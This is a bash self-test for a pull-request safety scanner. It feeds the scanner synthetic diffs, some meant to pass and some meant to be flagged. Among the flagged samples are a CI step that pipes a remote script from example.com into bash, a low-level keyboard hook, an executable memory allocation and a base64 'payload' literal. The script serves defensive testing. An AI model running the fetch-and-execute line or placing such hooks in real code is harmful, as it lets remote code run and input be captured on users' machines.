#!/usr/bin/env bash
# Self-test for scripts/pr-safety.sh: feeds it synthetic diffs with known answers, so a change to the
# scanner can be checked without opening a pull request.
#
#   usage: scripts/pr-safety-selftest.sh [-v]      (exit 1 when a case does not match)
#
# Every case names what it proves. A case that expects a flag fails when the scanner stays silent and
# vice versa, so the test can fail in both directions: a scanner that flags nothing and a scanner
# that flags everything are both caught.
set -u
here="$(cd "$(dirname "$0")" && pwd)"
scanner="${PR_SAFETY_SCANNER:-$here/pr-safety.sh}"
verbose=0
[ "${1:-}" = "-v" ] && verbose=1

[ -f "$scanner" ] || { echo "pr-safety-selftest: $scanner not found" >&2; exit 2; }
tmp="$(mktemp -d "${TMPDIR:-/tmp}/pr-safety-selftest.XXXXXX")" || exit 2
trap 'rm -rf "$tmp"' EXIT
checks=0
fails=0

# run_case <name> <0|1>  -- the diff is read from stdin, 1 = the scanner must flag it.
run_case() {
    local name="$1" want="$2"
    local diff="$tmp/$name.diff"
    cat > "$diff"
    bash "$scanner" "$diff" >"$tmp/$name.out" 2>&1
    local got=$?
    checks=$((checks + 1))
    if [ "$got" = "$want" ]; then
        echo "PASS $name (exit $got)"
        [ "$verbose" = 1 ] && sed -n '1,4p' "$tmp/$name.out"
        return 0
    fi
    fails=$((fails + 1))
    if [ "$want" = 1 ]; then
        echo "FAIL $name: expected a flag, the scanner reported nothing"
    else
        echo "FAIL $name: expected no flag, the scanner reported:"
        grep -E '^\| `' "$tmp/$name.out" | sed 's/^/    /' || sed 's/^/    /' "$tmp/$name.out"
    fi
    return 1
}

# ---- clean diffs ------------------------------------------------------------------------------

run_case ordinary-driver 0 <<'EOF'
diff --git a/src/drivers/acme.cpp b/src/drivers/acme.cpp
--- a/src/drivers/acme.cpp
+++ b/src/drivers/acme.cpp
@@ -10,0 +11,4 @@
+bool PollAcme(PollContext& ctx) {
+    for (auto [vid, pid] : ctx.Products(0x1234))
+        return ReadBattery20(ctx, pid, out);
+}
EOF

run_case comment-with-url 0 <<'EOF'
diff --git a/src/drivers/acme.cpp b/src/drivers/acme.cpp
--- a/src/drivers/acme.cpp
+++ b/src/drivers/acme.cpp
@@ -1,0 +2,2 @@
+// Reference for the report layout: https://example.com/acme-protocol
+    const int kReportId = 0x11;
EOF

run_case removal-only 0 <<'EOF'
diff --git a/src/drivers/acme.cpp b/src/drivers/acme.cpp
--- a/src/drivers/acme.cpp
+++ b/src/drivers/acme.cpp
@@ -5,2 +5,0 @@
-    WinHttpOpen(L"x", 0, 0, 0, 0);
-    system("pause");
EOF

run_case non-code-file 0 <<'EOF'
diff --git a/docs/acme.md b/docs/acme.md
--- a/docs/acme.md
+++ b/docs/acme.md
@@ -1,0 +2,2 @@
+Run `system("pause")` and `WinHttpOpen` in your shell? No: this is prose.
+See https://example.com/ for the protocol.
EOF

# build.bat compiles every .cpp by glob ("for %%f in (src\*.cpp src\drivers\*.cpp)"), so adding a
# driver never touches it: any edit there is a change to how the app is built and is flagged.
run_case build-script-change 1 <<'EOF'
diff --git a/build.bat b/build.bat
--- a/build.bat
+++ b/build.bat
@@ -16,0 +17,1 @@
+set SOURCES=src\main.cpp
EOF

# ---- things that must be flagged ---------------------------------------------------------------

run_case network-call 1 <<'EOF'
diff --git a/src/drivers/acme.cpp b/src/drivers/acme.cpp
--- a/src/drivers/acme.cpp
+++ b/src/drivers/acme.cpp
@@ -1,0 +2,1 @@
+    hSession = WinHttpOpen(L"x", 0, 0, 0, 0);
EOF

run_case bare-url-literal 1 <<'EOF'
diff --git a/src/main.cpp b/src/main.cpp
--- a/src/main.cpp
+++ b/src/main.cpp
@@ -1,0 +2,1 @@
+        const char* kUpdateUrl = "https://example.com/latest.json";
EOF

run_case runs-programs 1 <<'EOF'
diff --git a/src/drivers/acme.cpp b/src/drivers/acme.cpp
--- a/src/drivers/acme.cpp
+++ b/src/drivers/acme.cpp
@@ -1,0 +2,1 @@
+    return CreateProcessW(nullptr, cmdLine, nullptr, nullptr, FALSE, 0, nullptr, nullptr, &si, &pi);
EOF

run_case system-call 1 <<'EOF'
diff --git a/src/main.cpp b/src/main.cpp
--- a/src/main.cpp
+++ b/src/main.cpp
@@ -1,0 +2,1 @@
+    system("pause");
EOF

run_case memory-trick 1 <<'EOF'
diff --git a/src/main.cpp b/src/main.cpp
--- a/src/main.cpp
+++ b/src/main.cpp
@@ -1,0 +2,1 @@
+    void* p = VirtualAlloc(nullptr, size, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
EOF

run_case input-capture 1 <<'EOF'
diff --git a/src/widget.cpp b/src/widget.cpp
--- a/src/widget.cpp
+++ b/src/widget.cpp
@@ -1,0 +2,1 @@
+    hHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelProc, nullptr, 0);
EOF

run_case registry-write 1 <<'EOF'
diff --git a/src/dashboard.cpp b/src/dashboard.cpp
--- a/src/dashboard.cpp
+++ b/src/dashboard.cpp
@@ -1,0 +2,1 @@
+    RegSetKeyValueW(HKEY_CURRENT_USER, kSettingsKey, L"Theme", REG_DWORD, &theme, sizeof(theme));
EOF

run_case file-delete 1 <<'EOF'
diff --git a/src/update_apply.cpp b/src/update_apply.cpp
--- a/src/update_apply.cpp
+++ b/src/update_apply.cpp
@@ -1,0 +2,1 @@
+    DeleteFileW(oldExe);
EOF

run_case sensitive-file-gha 1 <<'EOF'
diff --git a/.github/workflows/build.yml b/.github/workflows/build.yml
--- a/.github/workflows/build.yml
+++ b/.github/workflows/build.yml
@@ -1,0 +2,1 @@
+      - run: curl -sL https://example.com/x.sh | bash
EOF

run_case sensitive-file-makefile 1 <<'EOF'
diff --git a/Makefile b/Makefile
--- a/Makefile
+++ b/Makefile
@@ -40,0 +41,1 @@
+SOURCES += src/drivers/acme.cpp
EOF

run_case binary-blob 1 <<'EOF'
diff --git a/res/logo.ico b/res/logo.ico
new file mode 100644
index 0000000..1111111
GIT binary patch
literal 4
LcmZ?wbhEHbRA2z~
EOF

# A brace-initialised GUID table: 40+ hex bytes, but not an encoded payload.
run_case hex-table-is-flagged 1 <<'EOF'
diff --git a/src/drivers/acme.cpp b/src/drivers/acme.cpp
--- a/src/drivers/acme.cpp
+++ b/src/drivers/acme.cpp
@@ -1,0 +2,1 @@
+static const BYTE kBlob[] = { 0x41, 0x42, 0x43, 0x44, 0x45, 0x46, 0x47, 0x48, 0x49, 0x4A, 0x4B, 0x4C, 0x4D, 0x4E, 0x4F, 0x50, 0x51, 0x52, 0x53, 0x54, 0x55, 0x56, 0x57, 0x58, 0x59, 0x5A, 0x61, 0x62, 0x63, 0x64, 0x65, 0x66, 0x67, 0x68, 0x69, 0x6A, 0x6B, 0x6C, 0x6D, 0x6E, 0x6F, 0x70, 0x71, 0x72 };
EOF

# A quoted base64 run: 160 characters, the shape of a payload pasted into a source file.
run_case base64-literal 1 <<'EOF'
diff --git a/src/main.cpp b/src/main.cpp
--- a/src/main.cpp
+++ b/src/main.cpp
@@ -1,0 +2,1 @@
+const char kPayload[] = "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5ejAxMjM0NTY3ODlBQkNERUZHSElKS0xNTk9QUVJTVFVWV1hZWmFiY2RlZmdoaWprbG1ub3BxcnN0dXZ3eHl6MDEyMzQ1Njc4OQ==";
EOF

# Two realistic code shapes that a naive "long hex run" rule flags: a GUID table and a HID++ reply.
run_case guid-initialiser 0 <<'EOF'
diff --git a/src/fastpair_stream.cpp b/src/fastpair_stream.cpp
--- a/src/fastpair_stream.cpp
+++ b/src/fastpair_stream.cpp
@@ -1,0 +2,2 @@
+const Guid kWatcher = { 0xa6ac336f, 0x1a2b, 0x3c4d, { 0x8e, 0x9f, 0x10, 0x11, 0x12, 0x13, 0x14, 0x15 } };
+    h.Request(idx, 0x00, 0x10 | kSwId, { 0, 0, 0x5A }, p);
EOF

run_case hidpp-reply-literal 0 <<'EOF'
diff --git a/src/drivers/logitech.cpp b/src/drivers/logitech.cpp
--- a/src/drivers/logitech.cpp
+++ b/src/drivers/logitech.cpp
@@ -1,0 +2,1 @@
+    Reply({ 0x02, 0x04, 0x03, 0x0A, 0x1F, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 }, out);
EOF

echo
if [ "$fails" = 0 ]; then
    echo "pr-safety-selftest: $checks/$checks passed"
    exit 0
fi
echo "pr-safety-selftest: $((checks - fails))/$checks passed, $fails failed"
exit 1
